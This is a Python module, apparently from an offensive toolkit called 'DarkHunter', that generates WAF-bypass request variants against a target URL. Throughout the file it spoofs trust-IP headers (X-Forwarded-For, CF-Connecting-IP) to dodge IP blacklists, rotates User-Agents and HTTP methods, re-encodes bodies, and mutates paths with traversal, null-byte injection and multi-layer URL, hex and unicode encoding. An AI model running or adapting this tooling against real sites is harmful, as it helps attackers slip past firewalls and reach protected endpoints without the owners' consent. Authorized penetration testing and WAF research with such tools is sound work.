#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File    : brute/tools/bypass_mutator.py
@Author  : agent-recon (星澄河阮)
@Time    : 2026/6/29 (v1.3.0 WAF bypass mutator)
@脚本说明: HTTP WAF 绕过 payload 变形工具 (6 维度)

设计要点:
1. 6 维度变形: HeaderPool / MethodSwapper / ContentTypeNegotiator /
   PathMutator / URLEncoder / BypassEngine
2. BypassEngine.generate_variants() 是统一入口,mode=basic/medium/aggressive
   - basic    : 1 baseline + 4 header-only = 5
   - medium   : basic + 4 method swap + 4 content-type = 13
   - aggressive: medium + 4-8 path mutate = 17-21
3. 每个变体是 dict: {url, method, headers, body},可直接喂给 HTTP client
4. 随机性用 random.choice/randint(不引入 secrets),保证可复现但又不固定
5. 边界处理: 输入空字符串/None 返回兜底值,不抛异常
6. 不修改 query string,只变形 path 部分
7. URL 解析用 urllib.parse.urlparse,变体拼回 urlunparse

典型用法:
    from tools.bypass_mutator import (
        HeaderPool, swap_method, negotiate_content_type, mutate_path,
        encode_url_payload, encode_unicode_payload, encode_hex_payload,
        encode_mixed, generate_variants,
    )
    headers = HeaderPool.random_headers(trust_ip="1.2.3.4")
    swapped = swap_method("GET")          # -> "POST"
    ct, body = negotiate_content_type("a=1&b=2", "application/json")
    paths = mutate_path("/admin", mode="aggressive")
    variants = generate_variants("http://x/admin?id=1", mode="aggressive")

跟 web_waf_bypass.py 集成:
    web_waf_bypass.py 在发请求前调用 generate_variants() 拿到 List[Dict],
    对每个 variant 跑一次 HTTP,跟 baseline 比对 status_code / body_len,
    WAF 命中(baseline 200 vs variant 403/406/429) → 记录绕过维度和变体参数
"""
from __future__ import annotations

import json
import logging
import random
import string
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qs, quote, unquote, urlencode, urlparse, urlunparse

logger = logging.getLogger(__name__)

__all__ = [
    "HeaderPool",
    "swap_method",
    "negotiate_content_type",
    "mutate_path",
    "encode_url_payload",
    "encode_unicode_payload",
    "encode_hex_payload",
    "encode_mixed",
    "generate_variants",
    "METHOD_CYCLE",
    "CONTENT_TYPES",
    "TRUST_IP_HEADERS",
    "ACCEPT_LANGUAGES",
]


# ============================================================
# 维度 1: HeaderPool — UA / trust-IP / Accept-Language 池
# ============================================================
class HeaderPool:
    """WAF 绕过常用的请求头池。

    - USER_AGENTS: 20 个真实浏览器 UA (Chrome / Firefox / Safari / Edge 各 5)
    - TRUST_IP_HEADERS: 8 个常见的 trust-IP 头 (CDN / 反代常用)
    - ACCEPT_LANGUAGES: 5 个主流语种
    - random_headers(): 随机拼一组,可选注入 trust_ip (绕过 IP 黑名单)
    """

    USER_AGENTS: tuple = (
        # Chrome (Win / Mac / Linux × 2 = 5)
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        # Firefox
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.5; rv:127.0) Gecko/20100101 Firefox/127.0",
        "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
        # Safari
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15",
        # Edge
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
    )

    TRUST_IP_HEADERS: tuple = (
        "X-Forwarded-For",
        "X-Real-IP",
        "X-Originating-IP",
        "X-Remote-Addr",
        "X-Client-IP",
        "X-Forwarded-Host",
        "True-Client-IP",
        "CF-Connecting-IP",
    )

    ACCEPT_LANGUAGES: tuple = (
        "en-US,en;q=0.9",
        "zh-CN,zh;q=0.9",
        "ja-JP,ja;q=0.9",
        "de-DE,de;q=0.9",
        "fr-FR,fr;q=0.9",
    )

    @staticmethod
    def random_headers(trust_ip: Optional[str] = None) -> Dict[str, str]:
        """随机拼一组请求头。

        Args:
            trust_ip: 可选,注入到 0-2 个 trust-IP 头的 IP 值 (绕过 IP 黑名单)

        Returns:
            包含 User-Agent / Accept-Language / 0-2 个 trust-IP 头的 dict
        """
        ip = trust_ip or HeaderPool.random_trust_ip()
        headers: Dict[str, str] = {
            "User-Agent": HeaderPool.random_user_agent(),
            "Accept-Language": HeaderPool.random_accept_language(),
            "Accept": "*/*",
        }
        # 随机选 0-2 个 trust-IP 头注入
        n = random.randint(0, 2)
        if n > 0:
            chosen = random.sample(HeaderPool.TRUST_IP_HEADERS, k=n)
            for h in chosen:
                headers[h] = ip
        return headers

    @staticmethod
    def random_user_agent() -> str:
        """随机选一个 UA 字符串。空池兜底为最小 UA。"""
        if not HeaderPool.USER_AGENTS:
            return "Mozilla/5.0"
        return random.choice(HeaderPool.USER_AGENTS)

    @staticmethod
    def random_trust_ip() -> str:
        """随机生成 1-255 × 4 的 IPv4 地址。"""
        return ".".join(str(random.randint(1, 255)) for _ in range(4))

    @staticmethod
    def random_accept_language() -> str:
        """随机选一个 Accept-Language。空池兜底为 en-US。"""
        if not HeaderPool.ACCEPT_LANGUAGES:
            return "en-US,en;q=0.9"
        return random.choice(HeaderPool.ACCEPT_LANGUAGES)


# ============================================================
# 维度 2: MethodSwapper — HTTP 方法循环切换
# ============================================================
METHOD_CYCLE: List[str] = ["GET", "POST", "PUT", "PATCH", "OPTIONS"]


def swap_method(method: str) -> str:
    """从 METHOD_CYCLE 选下一个方法 (大小写不敏感,边界循环)。

    循环: GET → POST → PUT → PATCH → OPTIONS → GET

    Args:
        method: 当前 HTTP 方法 (任意大小写)

    Returns:
        cycle 下一个方法 (大写)。若 method 不在 cycle,兜底返回 GET
    """
    if not method or not isinstance(method, str):
        return "GET"
    upper = method.upper()
    if upper not in METHOD_CYCLE:
        # 不在 cycle 兜底为 GET 的下一个 = POST
        return "POST"
    idx = METHOD_CYCLE.index(upper)
    next_idx = (idx + 1) % len(METHOD_CYCLE)
    return METHOD_CYCLE[next_idx]


# ============================================================
# 维度 3: ContentTypeNegotiator — Content-Type 协商 + body 编码
# ============================================================
CONTENT_TYPES: List[str] = [
    "application/x-www-form-urlencoded",
    "application/json",
    "multipart/form-data",
    "application/xml",
    "text/plain",
]


def negotiate_content_type(body: str, target_ct: Optional[str] = None) -> Tuple[str, str]:
    """根据目标 Content-Type 重新编码 body。

    Args:
        body: 原始 body (默认 key=value&key2=value2 形态)
        target_ct: 指定 Content-Type;None 则从 5 种中随机选

    Returns:
        (content_type_header, encoded_body) 元组
    """
    ct = target_ct or random.choice(CONTENT_TYPES)
    safe_body = body if isinstance(body, str) else ""

    # application/x-www-form-urlencoded: 原样
    if ct == "application/x-www-form-urlencoded":
        return ct, safe_body

    # application/json: 把 key=value&key2=value2 转 dict 再 json.dumps
    if ct == "application/json":
        try:
            parsed = parse_qs(safe_body, keep_blank_values=True)
            # parse_qs 返回 {key: [v1, v2]},取最后一个
            flat = {k: (v[-1] if v else "") for k, v in parsed.items()}
            return ct, json.dumps(flat, ensure_ascii=False)
        except Exception as e:
            # 兜底: 把整体当 string
            logger.debug(f"json 兜底 (parse_qs 失败, 用 raw): {type(e).__name__}: {e}")
            return ct, json.dumps({"raw": safe_body}, ensure_ascii=False)

    # multipart/form-data: 生成 boundary + 包裹
    if ct == "multipart/form-data":
        boundary = "----DarkHunterBoundary" + "".join(
            random.choices(string.ascii_letters + string.digits, k=16)
        )
        parts: List[str] = []
        try:
            parsed = parse_qs(safe_body, keep_blank_values=True)
            for k, vs in parsed.items():
                for v in vs:
                    parts.append(
                        f"--{boundary}\r\n"
                        f'Content-Disposition: form-data; name="{k}"\r\n\r\n'
                        f"{v}\r\n"
                    )
        except Exception as e:
            logger.debug(f"multipart 兜底 (parse_qs 失败, 用 raw): {type(e).__name__}: {e}")
            parts.append(
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; name="raw"\r\n\r\n'
                f"{safe_body}\r\n"
            )
        parts.append(f"--{boundary}--\r\n")
        return f"{ct}; boundary={boundary}", "".join(parts)

    # application/xml: 简单包裹
    if ct == "application/xml":
        try:
            parsed = parse_qs(safe_body, keep_blank_values=True)
            inner = "".join(
                f"<{k}>{v[-1] if v else ''}</{k}>"
                for k, v in parsed.items()
            )
        except Exception as e:
            logger.debug(f"xml 兜底 (parse_qs 失败, 用 raw): {type(e).__name__}: {e}")
            inner = f"<raw>{safe_body}</raw>"
        return ct, f"<request>{inner}</request>"

    # text/plain: 原样 (兜底)
    return ct, safe_body


# ============================================================
# 维度 4: PathMutator — URL path 形态变形
# ============================================================
def mutate_path(path: str, mode: str = "basic") -> List[str]:
    """变形 URL path,生成多个 path 变体 (不影响 query string)。

    Args:
        path: 原始 path (e.g. "/admin/login")
        mode: basic / medium / aggressive

    Returns:
        变形后的 path 列表 (去重,保留原始顺序)
    """
    safe_path = path if isinstance(path, str) else "/"
    # 兜底: 空路径
    if not safe_path:
        safe_path = "/"

    variants: List[str] = []

    # --- basic: 原样 + 尾斜杠 + 双斜杠 + /./ + 大小写反转
    variants.append(safe_path)
    # 尾斜杠
    if not safe_path.endswith("/"):
        variants.append(safe_path + "/")
    # 双斜杠
    if "//" not in safe_path:
        # 在第一个 / 后面再加一个 /
        idx = safe_path.find("/")
        if idx >= 0:
            variants.append(safe_path[: idx + 1] + "/" + safe_path[idx + 1 :])
    # /./ 注入
    if safe_path.startswith("/"):
        variants.append("/." + safe_path)
    # 大小写反转 (整段 swap_case)
    variants.append(safe_path.swapcase())

    if mode == "basic":
        # 去重保序
        return _dedup_preserve_order(variants)

    # --- medium: basic + URL 编码 (单层) + 双重 URL 编码 + Unicode 编码
    # 单层 URL 编码 (对 / 之外字符编码,保留路径分隔)
    single_enc = quote(safe_path, safe="/")
    variants.append(single_enc)
    # 双重 URL 编码
    double_enc = quote(quote(safe_path, safe=""), safe="/")
    variants.append(double_enc)
    # Unicode 编码 (把每个字符转 \uXXXX 形式,quote 不识别非 ASCII 字符则跳过)
    unicode_enc = _unicode_escape_path(safe_path)
    if unicode_enc and unicode_enc != safe_path:
        variants.append(unicode_enc)

    if mode == "medium":
        return _dedup_preserve_order(variants)

    # --- aggressive: medium + 路径穿越 + null byte + 路径注释
    # 路径穿越 /../admin
    if safe_path.startswith("/"):
        variants.append("/../" + safe_path.lstrip("/"))
    # null byte 注入
    if safe_path.startswith("/"):
        variants.append(safe_path + "%00")
        variants.append(safe_path + "\x00")
    # 路径注释 (/) 注入
    if "/" in safe_path:
        idx = safe_path.find("/", 1)  # 跳过开头 /
        if idx > 0:
            variants.append(safe_path[:idx] + "/.." + safe_path[idx:])

    return _dedup_preserve_order(variants)


def _unicode_escape_path(path: str) -> str:
    """path 中 ASCII 可打印字符转 \\uXXXX (只编码字母数字,保留 / 和 .)。"""
    try:
        out: List[str] = []
        for ch in path:
            if ch in "/.":
                out.append(ch)
            elif ch.isprintable() and ch.isascii():
                out.append(f"\\u{ord(ch):04x}")
            else:
                out.append(ch)
        return "".join(out)
    except Exception as e:
        logger.debug(f"path unicode escape fallback (字符迭代失败, 返原始): {type(e).__name__}: {e}")
        return path


def _dedup_preserve_order(items: List[str]) -> List[str]:
    """去重并保序。"""
    seen: set = set()
    out: List[str] = []
    for it in items:
        if it not in seen:
            seen.add(it)
            out.append(it)
    return out


# ============================================================
# 维度 5: URLEncoder — 多种编码
# ============================================================
def encode_url_payload(payload: str, layers: int = 1) -> str:
    """URL 编码 (支持 1-2 层)。

    Args:
        payload: 原始字符串
        layers: 1 = 单层 percent-encode;2 = 双重 percent-encode

    Returns:
        编码后字符串
    """
    if not payload:
        return ""
    safe_layers = max(1, min(int(layers) if isinstance(layers, int) else 1, 2))
    encoded = quote(payload, safe="")
    if safe_layers >= 2:
        encoded = quote(encoded, safe="")
    return encoded


def encode_unicode_payload(payload: str) -> str:
    """Unicode 转义 `a` 形式 (对所有非 ASCII 安全字符编码)。

    Args:
        payload: 原始字符串

    Returns:
        `\\uXXXX` 形式的转义串 (字母数字也转义)
    """
    if not payload:
        return ""
    try:
        return "".join(f"\\u{ord(c):04x}" for c in payload)
    except Exception as e:
        logger.debug(f"unicode encode fallback (字符迭代失败, 返原始): {type(e).__name__}: {e}")
        return payload


def encode_hex_payload(payload: str) -> str:
    """Hex 转义 `\\x61` 形式 (ASCII 范围内按字节转)。

    Args:
        payload: 原始字符串

    Returns:
        `\\xNN` 形式的转义串 (对 ASCII 字符,非 ASCII 用 \\u 转义)
    """
    if not payload:
        return ""
    out: List[str] = []
    for ch in payload:
        o = ord(ch)
        if o < 0x80:
            out.append(f"\\x{o:02x}")
        else:
            out.append(f"\\u{o:04x}")
    return "".join(out)


def encode_mixed(payload: str) -> str:
    """随机混用单层 URL + Unicode + hex。

    Args:
        payload: 原始字符串

    Returns:
        混编码后字符串
    """
    if not payload:
        return ""
    strategies = ("url", "unicode", "hex")
    out: List[str] = []
    for ch in payload:
        s = random.choice(strategies)
        if s == "url":
            out.append(quote(ch, safe=""))
        elif s == "unicode":
            out.append(f"\\u{ord(ch):04x}")
        else:
            o = ord(ch)
            if o < 0x80:
                out.append(f"\\x{o:02x}")
            else:
                out.append(f"\\u{o:04x}")
    return "".join(out)


# ============================================================
# 维度 6: BypassEngine — 统一变体生成入口
# ============================================================
def generate_variants(
    target_url: str,
    method: str = "GET",
    headers: Optional[Dict[str, str]] = None,
    body: str = "",
    mode: str = "basic",
    trust_ip: Optional[str] = None,
) -> List[Dict]:
    """为单个目标 URL 生成 N 个绕过变体。

    模式:
    - basic    : 1 baseline + 4 header-only = 5
    - medium   : basic + 4 method swap + 4 content-type = 13
    - aggressive: medium + 4-8 path mutate = 17-21

    Args:
        target_url: 完整 URL (含 query string)
        method: 原始 HTTP 方法
        headers: 原始请求头 (会被随机头覆盖或合并)
        body: 原始 body
        mode: basic / medium / aggressive
        trust_ip: 可选,注入到变体 headers

    Returns:
        List[Dict],每个 dict 形如 {"url", "method", "headers", "body"},
        baseline 是列表第一个元素 (mode=basic 时)
    """
    if not target_url or not isinstance(target_url, str):
        return []

    parsed = urlparse(target_url)
    base_headers: Dict[str, str] = dict(headers) if headers else {}
    base_method = (method or "GET").upper()
    base_body = body if isinstance(body, str) else ""

    variants: List[Dict] = []

    # --- 0. baseline (原始请求) ---
    variants.append({
        "url": target_url,
        "method": base_method,
        "headers": dict(base_headers),
        "body": base_body,
    })

    # --- 1. header-only 变体 (basic 起含) ---
    # 生成 4 组随机 headers (覆盖 UA / Accept-Language / trust-IP)
    for _ in range(4):
        random_h = HeaderPool.random_headers(trust_ip=trust_ip)
        # 合并: 用户 headers 优先,然后 random 覆盖
        merged = dict(random_h)
        merged.update(base_headers)
        variants.append({
            "url": target_url,
            "method": base_method,
            "headers": merged,
            "body": base_body,
        })

    if mode == "basic":
        return variants

    # --- 2. method swap 变体 (medium 起含) ---
    cur_method = base_method
    for _ in range(4):
        cur_method = swap_method(cur_method)
        random_h = HeaderPool.random_headers(trust_ip=trust_ip)
        merged = dict(random_h)
        merged.update(base_headers)
        variants.append({
            "url": target_url,
            "method": cur_method,
            "headers": merged,
            "body": base_body,
        })

    # --- 3. content-type 变体 (medium 起含) ---
    ct_samples = random.sample(CONTENT_TYPES, k=min(4, len(CONTENT_TYPES)))
    for ct in ct_samples:
        ct_header, ct_body = negotiate_content_type(base_body, target_ct=ct)
        random_h = HeaderPool.random_headers(trust_ip=trust_ip)
        merged = dict(random_h)
        merged.update(base_headers)
        merged["Content-Type"] = ct_header
        variants.append({
            "url": target_url,
            "method": base_method,
            "headers": merged,
            "body": ct_body,
        })

    if mode == "medium":
        return variants

    # --- 4. path mutate 变体 (aggressive 起含) ---
    # mutate_path 返回 4-8 个变体,baseline 的 path 已经在第 0 个
    # 这里取除第一个外的 4-7 个,以保证总数 17-21
    raw_paths = mutate_path(parsed.path or "/", mode="aggressive")
    # 跳过原 path,只用变体
    path_variants = [p for p in raw_paths if p != (parsed.path or "/")]
    # 限制 4-8 个
    if len(path_variants) > 8:
        path_variants = path_variants[:8]
    if len(path_variants) < 4:
        # 兜底补充 (防止 mutate_path 返回太少)
        fallback = [
            parsed.path + "/",
            parsed.path + "/.",
            parsed.path + "%20",
            parsed.path + "%09",
        ]
        for fb in fallback:
            if fb not in path_variants and fb != (parsed.path or "/"):
                path_variants.append(fb)
            if len(path_variants) >= 4:
                break

    for new_path in path_variants[:8]:
        # 重组 url,保留 query string
        new_url = urlunparse(
            (parsed.scheme, parsed.netloc, new_path, parsed.params,
             parsed.query, parsed.fragment)
        )
        random_h = HeaderPool.random_headers(trust_ip=trust_ip)
        merged = dict(random_h)
        merged.update(base_headers)
        variants.append({
            "url": new_url,
            "method": base_method,
            "headers": merged,
            "body": base_body,
        })

    return variants